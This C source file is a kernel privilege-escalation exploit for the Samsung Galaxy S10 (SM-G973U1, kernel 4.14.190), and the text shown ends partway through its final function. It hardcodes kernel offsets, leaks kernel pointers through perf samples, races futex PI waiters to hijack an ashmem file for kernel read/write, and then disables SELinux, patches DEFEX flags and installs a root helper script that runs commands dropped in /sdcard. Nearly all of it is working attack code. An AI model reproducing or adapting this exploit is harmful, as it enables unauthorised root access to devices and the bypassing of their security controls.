/*
 * s10phy.c - open-source port of the S10 "phy 0 sx" route.
 *
 * Target: Samsung Galaxy S10 SM-G973U1, kernel 4.14.190 (G973U1UEU9IXE1).
 *
 * Flow (from the route description, not from the closed binary):
 *   1. KASLR slide comes from the tracefs oracle (slide.c).
 *   2. Leak the ashmem struct file pointer with perf samples + pread.
 *   3. Leak the kernel address of a vmspliced user page with perf samples.
 *   4. Plant a fake file_operations table and futex words into that page.
 *   5. Race the futex PI waiter with the ashmem file f_mode repair.
 *   6. Use the hijacked ashmem file for a kernel read/write primitive
 *      (cfg_rw through the ASHMEM_SET_NAME ioctl blob).
 *   7. Disable SELinux enforcing, write the helper script, set
 *      modprobe_path, trigger a module request, and let the root helper
 *      (/data/local/tmp/m.sh) run.
 *
 * This code builds, but has NOT been run on a device since it was written.
 * The kernel will panic on a bad guess. Test only with a recovery path.
 */

#define _GNU_SOURCE
#include <stdio.h>
#include <stdarg.h>
#include <stdint.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <fcntl.h>
#include <errno.h>
#include <sched.h>
#include <signal.h>
#include <time.h>
#include <dirent.h>
#include <pthread.h>
#include <stdatomic.h>
#include <sys/ioctl.h>
#include <sys/mman.h>
#include <sys/stat.h>
#include <sys/types.h>
#include <sys/socket.h>
#include <sys/uio.h>
#include <sys/wait.h>
#include <sys/xattr.h>
#include <sys/syscall.h>
#include <sys/resource.h>
#include <sys/prctl.h>
#include <linux/perf_event.h>
#include <linux/futex.h>

/* ------------------------------------------------------------------ */
/* Kernel offsets (SM-G973U1, 4.14.190-25741239-abG973U1UEU9IXE1)       */
/* ------------------------------------------------------------------ */
#define LINK_TEXT_BASE        0xffffff8008080000ULL
#define DIRECT_BASE           0xffffffc000000000ULL

#define OFF_ASHMEM_IOCTL      0x01046684ULL
#define OFF_ASHMEM_COMPAT     0x01046edcULL
#define OFF_ASHMEM_MMAP       0x01046f34ULL
#define OFF_ASHMEM_OPEN       0x010470a4ULL
#define OFF_CONFIGFS_READ     0x002be7c4ULL
#define OFF_CONFIGFS_WRITE    0x002becc4ULL
#define OFF_NOOP_LLSEEK       0x0020b474ULL
#define OFF_SELINUX_ENFORCING 0x02dd3ce8ULL  /* direct: 0x02e53ce8 */
#define OFF_MODPROBE_PATH     0x029b93c0ULL  /* direct: 0x02a393c0 */
#define OFF_CORE_PATTERN      0x029e6120ULL  /* direct: 0x02a66120 */
#define OFF_INIT_TASK         0x029a9780ULL  /* direct: 0x02a29780 */
#define OFF_ROOT_TASK_GROUP   0x02cf4e80ULL

/* Direct-map aliases (slide is added, then DIRECT_BASE is OR-ed in). */
#define DIR_SELINUX           0x02e53ce8ULL
#define DIR_MODPROBE          0x02a393c0ULL
#define DIR_CORE_PATTERN      0x02a66120ULL
#define DIR_INIT_TASK         0x02a29780ULL

/* struct task_struct / cred offsets used by the helper patch. */
#define TASK_TASKS_OFF        0x5a8
#define TASK_COMM_OFF         0x2b8
#define TASK_CRED_OFF         0x2b0
#define TASK_DEFEX_FLAG_OFF   0x100
/* Verified SM-G973U1 task_struct offsets (vmlinux disassembly):
 * comm@0x860 (__set_task_comm), pi_blocked_on@0x948 (rt_mutex_adjust_pi). */
#define TASK_COMM_S10         0x860
#define TASK_PI_BLOCKED_ON    0x948

static uint64_t g_slide;
static uint64_t g_text, g_dir;

static inline uint64_t text_addr(uint64_t off) { return g_text + off; }
static inline uint64_t dir_addr(uint64_t off)  { return DIRECT_BASE | (g_slide + off); }

/* ------------------------------------------------------------------ */
/* Logging                                                             */
/* ------------------------------------------------------------------ */
static int g_logfd = -1;
static void phy_log(const char *fmt, ...) {
    char buf[512];
    va_list ap;
    va_start(ap, fmt);
    int n = vsnprintf(buf, sizeof(buf) - 2, fmt, ap);
    va_end(ap);
    if (n < 0) return;
    if (n > (int)sizeof(buf) - 2) n = (int)sizeof(buf) - 2;
    buf[n++] = '\n';
    ssize_t r = write(2, buf, (size_t)n);
    if (g_logfd >= 0) { ssize_t r2 = write(g_logfd, buf, (size_t)n); (void)r2; }
    (void)r;
}

/* ------------------------------------------------------------------ */
/* Shared state for the futex/trigger threads                          */
/* ------------------------------------------------------------------ */
static atomic_int g_o_ready, g_w_locked, g_o_started, g_dance;
static atomic_int g_w_waiting, g_w_tid, g_sig_go, g_planted;
static atomic_int g_fire_done, g_w_nice;

static uint32_t *f1, *f2, *cyc;
static uint64_t g_file_kptr, g_page_kptr;
static uint64_t g_L, g_R, g_P;
static char g_name1[256];
static uint64_t g_xattr_buf;
static long g_sx_ret;
static int g_sx_err;
static int g_use_sx = 1, g_use_msg = 0;

static void msleep(int ms) {
    struct timespec ts;
    ts.tv_sec = ms / 1000;
    ts.tv_nsec = (long)(ms % 1000) * 1000000L;
    nanosleep(&ts, NULL);
}

static void park_forever(void) {
    for (;;) sleep(60);
}

static int futex_call(uint32_t *uaddr, int op, uint32_t val,
                      const struct timespec *to, uint32_t *uaddr2, uint32_t val3) {
    return (int)syscall(SYS_futex, uaddr, op, val, to, uaddr2, val3);
}

/* ------------------------------------------------------------------ */
/* Threads (layout taken from the futex PI handshake of this route)    */
/* ------------------------------------------------------------------ */
static void *o_fn(void *arg) {
    (void)arg;
    int tid = (int)syscall(SYS_gettid);
    *f2 = (uint32_t)tid;
    atomic_store(&g_o_ready, 1);
    while (!atomic_load(&g_w_locked)) sched_yield();
    atomic_store(&g_o_started, 1);
    phy_log("[tid] o=%d", tid);
    errno = 0;
    long r = syscall(SYS_futex, cyc, FUTEX_LOCK_PI, 0, NULL, NULL, 0);
    phy_log("[O] FLPI(cyc)=%ld/%d word=%u", r, errno, *cyc);
    park_forever();
    return NULL;
}

static void *t_fn(void *arg) {
    (void)arg;
    int tid = (int)syscall(SYS_gettid);
    phy_log("[tid] t=%d", tid);
    while (!atomic_load(&g_o_ready)) sched_yield();
    errno = 0;
    long r = syscall(SYS_futex, f2, FUTEX_LOCK_PI, 0, NULL, NULL, 0);
    phy_log("[T] FLPI(f2)=%ld/%d word=%u", r, errno, *f2);
    park_forever();
    return NULL;
}

/* SIGUSR1 handler: runs on the w thread's kernel stack and calls setxattr
 * with a 64 KiB value pointer from the slow-fault mapping. The kernel copies
 * the crafted name onto the same stack slot that holds the requeued futex
 * waiter. The handler must not return. */
static void on_usr1(int sig) {
    (void)sig;
    if (!atomic_load(&g_sig_go)) return;
    if (g_use_sx) {
        atomic_store(&g_planted, 1);
        errno = 0;
        long r = syscall(5 /* setxattr */, "/data/local/tmp", g_name1,
                         (void *)g_xattr_buf, (size_t)0x10000, 0);
        g_sx_ret = r;
        g_sx_err = errno;
    }
    /* Park without returning to the interrupted futex syscall. Like the
     * closed route, use nanosleep so the stale stack waiter survives and
     * the thread does not spin. */
    for (;;) {
        struct timespec ts = { 1, 0 };
        nanosleep(&ts, NULL);
    }
}

static void *w_fn_sig(void *arg) {
    (void)arg;
    /* The closed route pins this thread to CPU 1 so it runs concurrently
     * with the main thread on CPU 0 during the slow-fault window. */
    cpu_set_t wset;
    CPU_ZERO(&wset);
    CPU_SET(1, &wset);
    sched_setaffinity(0, sizeof(wset), &wset);
    struct sigaction sa;
    memset(&sa, 0, sizeof(sa));
    sa.sa_handler = on_usr1;
    sigemptyset(&sa.sa_mask);
    sigaction(SIGUSR1, &sa, NULL);
    sigset_t set;
    sigemptyset(&set);
    sigaddset(&set, SIGUSR1);
    sigprocmask(SIG_UNBLOCK, &set, NULL);

    int tid = (int)syscall(SYS_gettid);
    atomic_store(&g_w_tid, tid);
    phy_log("[tid] w=%d (sig)", tid);
    while (!atomic_load(&g_dance)) sched_yield();
    while (!atomic_load(&g_o_ready)) sched_yield();

    *f1 = 0;
    *cyc = 0;
    errno = 0;
    long r = syscall(SYS_futex, cyc, FUTEX_LOCK_PI, 0, NULL, NULL, 0);
    phy_log("[W] FLPI(cyc)=%ld/%d word=%u", r, errno, *cyc);
    atomic_store(&g_w_locked, 1);
    msleep(80);

    struct timespec ts;
    clock_gettime(CLOCK_MONOTONIC, &ts);
    ts.tv_sec += 5;
    atomic_store(&g_w_waiting, 1);
    errno = 0;
    r = syscall(SYS_futex, f1, FUTEX_WAIT_REQUEUE_PI, 0, &ts, f2, 0);
    phy_log("[W] wait_requeue_pi=%ld/%d", r, errno);
    park_forever();
    return NULL;
}

static void *wd_fn(void *arg) {
    (void)arg;
    msleep(2000);
    if (atomic_load(&g_fire_done))
        phy_log("[WD] trigger returned");
    else
        phy_log("[WD] sched_setattr never returned -> chain oops");
    park_forever();
    return NULL;
}

/* ------------------------------------------------------------------ */
/* Helper: perf leak                                                   */
/* ------------------------------------------------------------------ */
static void perf_attr_fill(uint8_t *a, uint64_t period, uint64_t sample_period,
                           uint64_t config1) {
    memset(a, 0, 0x88);
    *(uint32_t *)(a + 0x00) = 0;          /* hardware */
    *(uint32_t *)(a + 0x04) = 0x88;       /* size */
    *(uint64_t *)(a + 0x08) = 0;          /* config */
    *(uint64_t *)(a + 0x10) = period;
    *(uint64_t *)(a + 0x18) = sample_period; /* sample_type 0x40001 = IP|REGS_INTR */
    *(uint64_t *)(a + 0x28) = 0x51;
    *(uint32_t *)(a + 0x30) = 1;
    *(uint64_t *)(a + 0x60) = config1;
}

/* Exact perf sample parsing of the S10 route.
 * Each PERF_RECORD_SAMPLE holds: ip, nr, regs[nr].
 * Kernel functions hit during pread/tee tell us which register holds the
 * leaked object pointer (vfs_read: X0/X19, copy_page_to_iter: X0,
 * rb_insert_color: X1). */
struct s10_sample {
    uint64_t ip;
    uint64_t regs[40];
    int nr;
};

static void ring_copy(const uint8_t *data, uint64_t sz, uint64_t pos,
                      void *dst, uint64_t len) {
    uint8_t *d = dst;
    uint64_t off = pos & (sz - 1);
    uint64_t first = sz - off;
    if (first >= len) {
        memcpy(d, data + off, (size_t)len);
    } else {
        memcpy(d, data + off, (size_t)first);
        memcpy(d + first, data, (size_t)(len - first));
    }
}

static int ring_read_hdr(const uint8_t *data, uint64_t sz, uint64_t pos,
                         struct perf_event_header *h) {
    ring_copy(data, sz, pos, h, sizeof(*h));
    return 0;
}

static uint64_t ring_read64(const uint8_t *data, uint64_t sz, uint64_t pos) {
    uint64_t v;
    ring_copy(data, sz, pos, &v, 8);
    return v;
}

static int g_dbg_page = 1;

static int parse_sample(const uint8_t *data, uint64_t data_sz,
                        uint64_t payload_pos, uint64_t payload_len,
                        struct s10_sample *s) {
    uint8_t rec[0x808];
    uint64_t n = payload_len;
    if (n > sizeof(rec)) n = sizeof(rec);
    ring_copy(data, data_sz, payload_pos, rec, n);
    memset(s, 0, sizeof(*s));
    if (n < 16) return 0;
    memcpy(&s->ip, rec, 8);
    uint64_t nr;
    memcpy(&nr, rec + 8, 8);
    if (nr > 0x22) return 0;
    s->nr = (int)nr;
    uint64_t copy = nr * 8;
    if (copy > n - 16) copy = n - 16;
    if (copy > sizeof(s->regs)) copy = sizeof(s->regs);
    memcpy(s->regs, rec + 16, (size_t)copy);
    return 1;
}

static void hash_add(uint64_t *cands, uint32_t *cnts, uint64_t v) {
    uint32_t hash = (uint32_t)((v >> 12) & 0x1ff);
    for (uint32_t p = 0; p < 512; p++) {
        uint32_t idx = (hash + p) & 0x1ff;
        if (cnts[idx] == 0) { cands[idx] = v; cnts[idx] = 1; return; }
        if (cands[idx] == v) { if (cnts[idx] != 0xffffffffu) cnts[idx]++; return; }
    }
}

/* Walk all new sample records. Returns the number of records seen.
 * For each sample that falls in one of the two IP windows, picks the
 * register value and hashes it (value must be in 0xffffffc.......). */
static int scan_ring(struct perf_event_mmap_page *meta, uint8_t *data,
                     uint64_t data_sz,
                     uint64_t win1_lo, uint64_t win1_hi, int win1_reg,
                     uint64_t win2_lo, uint64_t win2_hi, int win2_reg,
                     int use_mask, uint64_t *cands, uint32_t *cnts,
                     int *hits) {
    uint64_t head = meta->data_head;
    __sync_synchronize();
    uint64_t tail = meta->data_tail;
    int samples = 0;
    while (tail + 8 <= head) {
        uint64_t hdr = ring_read64(data, data_sz, tail);
        uint64_t type = (uint32_t)hdr;
        uint64_t size = hdr >> 48;
        if (size < 8 || tail + size > head) break;
        if (type == PERF_RECORD_SAMPLE && size >= 24) {
            samples++;
            struct s10_sample s;
            if (parse_sample(data, data_sz, tail + 8, size - 8, &s)) {
                uint64_t ip = s.ip - g_slide; /* link-time address */
                int reg = -1;
                if (ip >= win2_lo && ip < win2_hi) reg = win2_reg;
                else if (ip >= win1_lo && ip < win1_hi) reg = win1_reg;
                if (reg >= 0 && reg < 40) {
                    uint64_t v = s.regs[reg];
                    if ((v >> 36) == 0xffffffcULL) {
                        if (use_mask && g_dbg_page && *hits < 12)
                            phy_log("[hit] iprel=%llx reg=%d raw=%016llx",
                                    (unsigned long long)(ip - LINK_TEXT_BASE), reg,
                                    (unsigned long long)v);
                        if (use_mask) v &= 0xffffffcffffff000ULL;
                        hash_add(cands, cnts, v);
                        (*hits)++;
                    }
                }
            }
        }
        tail += size;
    }
    meta->data_tail = tail;
    __sync_synchronize();
    return samples;
}

static int best_candidate(uint64_t *cands, uint32_t *cnts, uint64_t *out, uint32_t *outc) {
    int best = -1;
    uint32_t bestc = 0;
    for (int i = 0; i < 512; i++) {
        if (cnts[i] > bestc) { bestc = cnts[i]; best = i; }
    }
    if (best < 0) return -1;
    *out = cands[best];
    *outc = bestc;
    return 0;
}

static int ptr_like(uint64_t p) {
    return (p >= 0xffffff8000000000ULL && p < 0xffffffff00000000ULL);
}

/* ------------------------------------------------------------------ */
/* Helper: ashmem open (boot_id path, then /dev/ashmem*)               */
/* ------------------------------------------------------------------ */
static int open_ashmem_fd(void) {
    char boot[128] = {0};
    int fd = open("/proc/sys/kernel/random/boot_id", O_RDONLY | O_CLOEXEC);
    if (fd >= 0) {
        ssize_t n = read(fd, boot, sizeof(boot) - 1);
        close(fd);
        if (n > 0) {
            boot[n] = 0;
            boot[strcspn(boot, "\r\n")] = 0;
            char path[256];
            snprintf(path, sizeof(path), "/dev/ashmem%s", boot);
            int afd = open(path, O_RDWR | O_CLOEXEC);
            if (afd >= 0) { phy_log("[phy] ashmem path=%s", path); return afd; }
        }
    }
    fd = open("/dev/ashmem", O_RDWR | O_CLOEXEC);
    if (fd >= 0) { phy_log("[phy] ashmem path=/dev/ashmem"); return fd; }
    phy_log("[phy] open ashmem failed %d", errno);
    return -1;
}

/* ------------------------------------------------------------------ */
/* cfg_rw: ASHMEM_SET_NAME ioctl blob + pread/pwrite on hijacked file  */
/* ------------------------------------------------------------------ */
#define ASHMEM_SET_NAME _IOW(0x77, 1, char[256])

static int cfg_ioctl(int fd, uint64_t target, size_t len) {
    uint8_t tpl[0x80];
    memset(tpl, 0, sizeof(tpl));
    const uint64_t magic = 0x6d6873612f766564ULL; /* "dev/ashm" */
    uint64_t off = magic - (uint64_t)len;
    uint64_t page = target - off;
    memcpy(tpl + 0x05, &page, 8);
    uint32_t zero = 0;
    memcpy(tpl + 0x3d, &zero, 4);
    memcpy(tpl + 0x45, &target, 8);
    uint32_t l32 = (uint32_t)len;
    memcpy(tpl + 0x4d, &l32, 4);

    /* The name sent to ASHMEM_SET_NAME must be a valid C string, so every
     * zero byte is sent as 1 first. Then each raw zero byte is restored by
     * re-issuing the ioctl with the name cut at that index, scanning from
     * high to low so later cuts do not disturb the earlier fixes. This is
     * the closed route's zero-fixup loop; without it the buffer mutex and
     * needs_read_fill fields would be 0x01 bytes. */
    uint8_t name[256];
    memset(name, 0x41, sizeof(name));
    for (int i = 0; i < 0x80; i++)
        name[i] = tpl[i] ? tpl[i] : 1;
    name[0x80] = 0;
    if (ioctl(fd, ASHMEM_SET_NAME, name) != 0) return -1;
    for (int i = 0x7f; i >= 0; i--) {
        if (tpl[i] != 0) continue;
        memset(name, 0x41, sizeof(name));
        for (int j = 0; j < i; j++)
            name[j] = tpl[j] ? tpl[j] : 1;
        name[i] = 0;
        if (ioctl(fd, ASHMEM_SET_NAME, name) != 0) return -1;
    }
    return 0;
}

static int cfg_rw(int fd, uint64_t target, void *buf, size_t len, int is_write) {
    if (cfg_ioctl(fd, target, len) != 0) return 0;
    if (is_write) {
        ssize_t r = pwrite(fd, buf, len, 0);
        return r == (ssize_t)len;
    }
    loff_t off = (loff_t)(0x6d6873612f766564ULL - (uint64_t)len);
    ssize_t r = pread(fd, buf, len, off);
    return r == (ssize_t)len;
}

/* ------------------------------------------------------------------ */
/* Stage 1: leak the ashmem struct file pointer (vfs_read registers)   */
/* ------------------------------------------------------------------ */
static uint64_t leak_file_ptr(int afd) {
    /* vfs_read: +0x00..+0x47 uses X0, +0x48..+0xef uses X19. */
    uint64_t w1_lo = LINK_TEXT_BASE + 0x20bad4ULL;
    uint64_t w1_hi = LINK_TEXT_BASE + 0x20bb1cULL;
    uint64_t w2_lo = LINK_TEXT_BASE + 0x20bb1cULL;
    uint64_t w2_hi = LINK_TEXT_BASE + 0x20bbc4ULL;
    for (int attempt = 0; attempt < 6; attempt++) {
        uint8_t attr[0x88];
        perf_attr_fill(attr, 40000, 0x40001, 0x7fffffff);
        errno = 0;
        long pfd = syscall(241 /* perf_event_open */, attr, 0, -1, -1, 0);
        if (pfd < 0) { phy_log("[f] perf errno=%d", errno); return 0; }
        void *pm = mmap(NULL, 0x41000, PROT_READ | PROT_WRITE, MAP_SHARED, (int)pfd, 0);
        if (pm == MAP_FAILED) { close((int)pfd); return 0; }
        struct perf_event_mmap_page *meta = (struct perf_event_mmap_page *)pm;
        uint8_t *data = (uint8_t *)pm + meta->data_offset;
        uint64_t data_sz = meta->data_size ? meta->data_size : (0x41000 - meta->data_offset);
        ioctl((int)pfd, PERF_EVENT_IOC_RESET, 0);
        ioctl((int)pfd, PERF_EVENT_IOC_ENABLE, 0);

        uint64_t cands[512]; uint32_t cnts[512];
        memset(cands, 0, sizeof(cands)); memset(cnts, 0, sizeof(cnts));
        int samples = 0, hits = 0;
        uint8_t one = 0;
        for (int iter = 0; iter < 120000; iter++) {
            for (int k = 0; k < 16; k++) (void)pread(afd, &one, 1, 0);
            __sync_synchronize();
            samples += scan_ring(meta, data, data_sz, w1_lo, w1_hi, 0,
                                 w2_lo, w2_hi, 19, 0, cands, cnts, &hits);
            uint64_t v; uint32_t c;
            if ((iter % 4096) == 0 && best_candidate(cands, cnts, &v, &c) == 0 && c >= 64 &&
                ptr_like(v + 0x18) && ptr_like(v + 0x20) &&
                ptr_like(v + 0x28) && ptr_like(v + 0x44)) {
                break;
            }
        }
        ioctl((int)pfd, PERF_EVENT_IOC_DISABLE, 0);
        munmap(pm, 0x41000);
        close((int)pfd);

        uint64_t best = 0; uint32_t bestc = 0;
        int br = best_candidate(cands, cnts, &best, &bestc);
        phy_log("[f] samples=%d hits=%d file=%016llx cnt=%u", samples, hits,
                (unsigned long long)best, bestc);
        if (br != 0 || bestc < 8) continue;
        if (!ptr_like(best + 0x18) || !ptr_like(best + 0x20) ||
            !ptr_like(best + 0x28) || !ptr_like(best + 0x44)) {
            phy_log("[f] weak candidate %016llx", (unsigned long long)best);
            continue;
        }
        return best;
    }
    return 0;
}

/* ------------------------------------------------------------------ */
/* Stage 2: leak kernel address of the vmspliced user page             */
/* (copy_page_to_iter X0, rb_insert_color X1)                          */
/* ------------------------------------------------------------------ */
static uint64_t leak_vmsplice_page(int afd, uint8_t **out_buf) {
    (void)afd;
    uint64_t w1_lo = LINK_TEXT_BASE + 0x4e1f7cULL;  /* copy_page_to_iter */
    uint64_t w1_hi = LINK_TEXT_BASE + 0x4e234cULL;
    uint64_t w2_lo = LINK_TEXT_BASE + 0x1700880ULL; /* rb_insert_color+0x1c */
    uint64_t w2_hi = LINK_TEXT_BASE + 0x1700aa4ULL;
    uint8_t *tmp = mmap(NULL, 0x2000, PROT_READ | PROT_WRITE,
                        MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
    if (tmp == MAP_FAILED) return 0;

    for (int attempt = 0; attempt < 80; attempt++) {
        uint8_t *buf = mmap(NULL, 0x2000, PROT_READ | PROT_WRITE,
                            MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
        if (buf == MAP_FAILED) break;
        memset(buf, 0x41, 0x2000);
        int p0[2];
        if (pipe(p0) != 0) { munmap(buf, 0x2000); break; }
        fcntl(p0[0], F_SETPIPE_SZ, 0x10000);
        fcntl(p0[1], F_SETPIPE_SZ, 0x10000);
        struct iovec iov;
        iov.iov_base = buf;
        iov.iov_len = 8000;
        ssize_t vs = vmsplice(p0[1], &iov, 1, 0);
        if (vs < 1) {
            close(p0[0]); close(p0[1]); munmap(buf, 0x2000); continue;
        }

        uint64_t cands[512]; uint32_t cnts[512];
        memset(cands, 0, sizeof(cands)); memset(cnts, 0, sizeof(cnts));
        int total_hits = 0;
        uint64_t best = 0; uint32_t bestc = 0;
        uint64_t found = 0;

        for (int pass = 0; pass < 12 && !found; pass++) {
            uint8_t attr[0x88];
            /* mask 0x100000 captures X20, the direct-map pointer set in
             * copy_page_to_iter. */
            perf_attr_fill(attr, 40000, 0x40001, 0x100000);
            errno = 0;
            long pfd = syscall(241, attr, 0, -1, -1, 0);
            if (pfd < 0) { phy_log("[phy] page perf errno=%d", errno); continue; }
            void *pm = mmap(NULL, 0x41000, PROT_READ | PROT_WRITE, MAP_SHARED, (int)pfd, 0);
            if (pm == MAP_FAILED) { close((int)pfd); continue; }
            struct perf_event_mmap_page *meta = (struct perf_event_mmap_page *)pm;
            uint8_t *data = (uint8_t *)pm + meta->data_offset;
            uint64_t data_sz = meta->data_size ? meta->data_size : (0x41000 - meta->data_offset);
            ioctl((int)pfd, PERF_EVENT_IOC_RESET, 0);
            ioctl((int)pfd, PERF_EVENT_IOC_ENABLE, 0);

            int p2[2];
            if (pipe(p2) != 0) { munmap(pm, 0x41000); close((int)pfd); break; }
            fcntl(p2[0], F_SETFL, 0x80800);
            fcntl(p2[1], F_SETFL, 0x80800);
            fcntl(p2[0], F_SETPIPE_SZ, 0x10000);
            fcntl(p2[1], F_SETPIPE_SZ, 0x10000);

            int samples = 0, hits = 0;
            for (int r = 0; r < 2500; r++) {
                ssize_t n = tee(p0[0], p2[1], 8000, 0);
                if (n > 0) (void)read(p2[0], tmp, (size_t)n);
                __sync_synchronize();
                samples += scan_ring(meta, data, data_sz, w1_lo, w1_hi, 0,
                                     w2_lo, w2_hi, 1, 1, cands, cnts, &hits);
            }
            close(p2[0]); close(p2[1]);
            ioctl((int)pfd, PERF_EVENT_IOC_DISABLE, 0);
            munmap(pm, 0x41000);
            close((int)pfd);
            total_hits += hits;
            g_dbg_page = (attempt == 0 && total_hits < 12);

            int br = best_candidate(cands, cnts, &best, &bestc);
            if (br == 0 && bestc >= 8 && best != 0 &&
                ((((uint32_t)(best + 0x1f)) & 0x64000u) == 0x60000u) &&
                ptr_like(best + 0x1f) && ptr_like(best + 0x618) &&
                ptr_like(best + 0x728) && ptr_like(best + 0x830) &&
                ptr_like(best + 0xc20)) {
                found = best;
            }
        }
        if (found) {
            phy_log("[leak] attempt=%d hit=%d total=%d page=%016llx cnt=%u",
                    attempt, total_hits > 0, total_hits,
                    (unsigned long long)best, bestc);
            *out_buf = buf;
            munmap(tmp, 0x2000);
            return best;
        }
        phy_log("[leak] attempt=%d samples=top=%016llx/%u bits=%x",
                attempt, (unsigned long long)best, bestc,
                (unsigned)(((uint32_t)(best + 0x1f)) & 0x64000u));
        /* Keep the mapping and pipe alive so the next attempt gets new
         * physical pages. */
        (void)p0;
    }
    munmap(tmp, 0x2000);
    return 0;
}

/* ------------------------------------------------------------------ */
/* install_root: SELinux off, helper script, modprobe_path, trigger    */
/* ------------------------------------------------------------------ */
static const char m_sh_script[] =
    "#!/system/bin/sh\n"
    "# /data is DEFEX-immutable for this helper; /sdcard is writable.\n"
    "while [ ! -e /sdcard/go ]; do :; done\n"
    "echo ROOT_HELPER > /sdcard/root_ok\n"
    "/vendor/bin/toybox_vendor id >> /sdcard/root_ok 2>&1\n"
    "/vendor/bin/toybox_vendor getenforce >> /sdcard/root_ok 2>&1\n"
    "echo READY >> /sdcard/root_ok\n"
    "while :; do if [ -s /sdcard/cmd.sh ]; then mv /sdcard/cmd.sh /sdcard/cmd.run 2>/dev/null && { /system/bin/sh /sdcard/cmd.run > /sdcard/cmd.out 2>&1; mv /sdcard/cmd.run /sdcard/cmd.done; }; fi; /vendor/bin/toybox_vendor sleep 1; done\n";

static int write_file_ro(const char *path, const char *data, size_t len, mode_t mode) {
    int fd = open(path, O_WRONLY | O_CREAT | O_TRUNC | O_CLOEXEC, mode);
    if (fd < 0) return -1;
    ssize_t r = write(fd, data, len);
    close(fd);
    chmod(path, mode);
    return r == (ssize_t)len ? 0 : -1;
}

static int defex_patch_comm(int afd, const char *name) {
    int count = 0;
    uint64_t head = dir_addr(DIR_INIT_TASK) + TASK_TASKS_OFF;
    uint64_t cur = 0;
    if (!cfg_rw(afd, head, &cur, 8, 0)) return 0;
    for (int i = 0; i < 0x1000; i++) {
        if (cur == head || !ptr_like(cur)) break;
        uint64_t task = cur - TASK_TASKS_OFF;
        char comm[17];
        memset(comm, 0, sizeof(comm));
        if (cfg_rw(afd, task + TASK_COMM_OFF, comm, 16, 0) &&
            strcmp(comm, name) == 0) {
            uint64_t cred = 0;
            uint32_t uid = 0xffffffffu;
            if (cfg_rw(afd, task + TASK_CRED_OFF, &cred, 8, 0) && ptr_like(cred)) {
                cfg_rw(afd, cred + 4, &uid, 4, 0);
            }
            if (uid == 0) {
                uint32_t one = 1;
                int wr = cfg_rw(afd, task + TASK_DEFEX_FLAG_OFF, &one, 4, 1);
                if (wr) count++;
                phy_log("[defex] %s task=%016llx uid=%u write=%d",
                        name, (unsigned long long)task, uid, wr);
            }
        }
        uint64_t next = 0;
        if (!cfg_rw(afd, cur, &next, 8, 0)) break;
        cur = next;
    }
    return count;
}

/* The fire leaves the w thread's pi_blocked_on pointing at the crafted
 * waiter on its kernel stack. Any later PI walk (for example, suspend
 * freezing the blocked o/t futex waiters) follows that pointer into the
 * fake page and panics in rb_erase_cached. Clear pi_blocked_on on all
 * tasks with our comm once the fire is done. */
/* Thread offsets for the S10 4.14 task_struct:
 * signal@0x890, signal->thread_head@+0x10, task->thread_node@0x768. */
#define TASK_SIGNAL_OFF       0x890
#define SIGNAL_THREAD_HEAD    0x10
#define TASK_THREAD_NODE_OFF  0x768

static int clear_thread_list(int afd, uint64_t leader, const char *want_comm) {
    uint64_t sig = 0;
    if (!cfg_rw(afd, leader + TASK_SIGNAL_OFF, &sig, 8, 0) || !ptr_like(sig)) {
        phy_log("[fix] bad signal ptr task=%016llx sig=%016llx",
                (unsigned long long)leader, (unsigned long long)sig);
        return 0;
    }
    uint64_t head = sig + SIGNAL_THREAD_HEAD;
    uint64_t entry = 0;
    if (!cfg_rw(afd, head, &entry, 8, 0)) return 0;
    int n = 0;
    for (int i = 0; i < 0x100; i++) {
        if (entry == head || !ptr_like(entry)) break;
        uint64_t task = entry - TASK_THREAD_NODE_OFF;
        char comm[17];
        memset(comm, 0, sizeof(comm));
        if (cfg_rw(afd, task + TASK_COMM_S10, comm, 16, 0) &&
            strcmp(comm, want_comm) == 0) {
            uint64_t blocked = 0;
            cfg_rw(afd, task + TASK_PI_BLOCKED_ON, &blocked, 8, 0);
            uint64_t zero = 0;
            int wr = 0;
            if (blocked != 0)
                wr = cfg_rw(afd, task + TASK_PI_BLOCKED_ON, &zero, 8, 1);
            uint64_t after = 1;
            cfg_rw(afd, task + TASK_PI_BLOCKED_ON, &after, 8, 0);
            phy_log("[fix] thread=%016llx comm=%s pi_blocked_on=%016llx wr=%d now=%016llx",
                    (unsigned long long)task, comm,
                    (unsigned long long)blocked, wr,
                    (unsigned long long)after);
            n++;
        }
        uint64_t next = 0;
        if (!cfg_rw(afd, entry, &next, 8, 0)) break;
        entry = next;
    }
    return n;
}

static int clear_pi_blocked_on(int afd, const char *want_comm) {
    uint64_t head = dir_addr(DIR_INIT_TASK) + TASK_TASKS_OFF;
    uint64_t cur = 0;
    if (!cfg_rw(afd, head, &cur, 8, 0)) return 0;
    for (int i = 0; i < 0x2000; i++) {
        if (cur == head || !ptr_like(cur)) break;
        uint64_t task = cur - TASK_TASKS_OFF;
        char comm[17];
        memset(comm, 0, sizeof(comm));
        if (cfg_rw(afd, task + TASK_COMM_S10, comm, 16, 0) &&
            strcmp(comm, want_comm) == 0) {
            phy_log("[fix] leader task=%016llx comm=%s",
                    (unsigned long long)task, comm);
            return clear_thread_list(afd, task, want_comm);
        }
        uint64_t next = 0;
        if (!cfg_rw(afd, cur, &next, 8, 0)) break;
        cur = next;
    }
    phy_log("[fix] leader comm=%s not found", want_comm);
    return 0;
}

static int trigger_modprobe(void) {
    pid_t p = fork();
    if (p < 0) return -1;
    if (p == 0) {
        socket(2, SOCK_STREAM, 999);
        socket(2, SOCK_DGRAM, 999);
        _exit(0);
    }
    int st = 0;
    waitpid(p, &st, 0);
    phy_log("[root] modprobe trigger status=%04x", st);
    return 0;
}

static pid_t trigger_core_pattern(void) {
    pid_t p = fork();
    if (p < 0) return -1;
    if (p == 0) {
        struct rlimit rl;
        rl.rlim_cur = RLIM_INFINITY;
        rl.rlim_max = RLIM_INFINITY;
        setrlimit(RLIMIT_CORE, &rl);
        signal(SIGSEGV, SIG_DFL);
        *(volatile int *)0 = 1;
        _exit(1);
    }
    return p;
}

static void install_root_new(int afd) {
    uint8_t zero = 0, readback = 0xee;
    uint64_t enforcing = dir_addr(DIR_SELINUX);
    int w = cfg_rw(afd, enforcing, &zero, 1, 1);
    cfg_rw(afd, enforcing, &readback, 1, 0);
    phy_log("[root] selinux_enforcing write=%d now=%u", w, readback);

    if (write_file_ro("/data/local/tmp/m.sh", m_sh_script,
                      sizeof(m_sh_script) - 1, 0755) != 0)
        phy_log("[root] m.sh write failed errno=%d", errno);

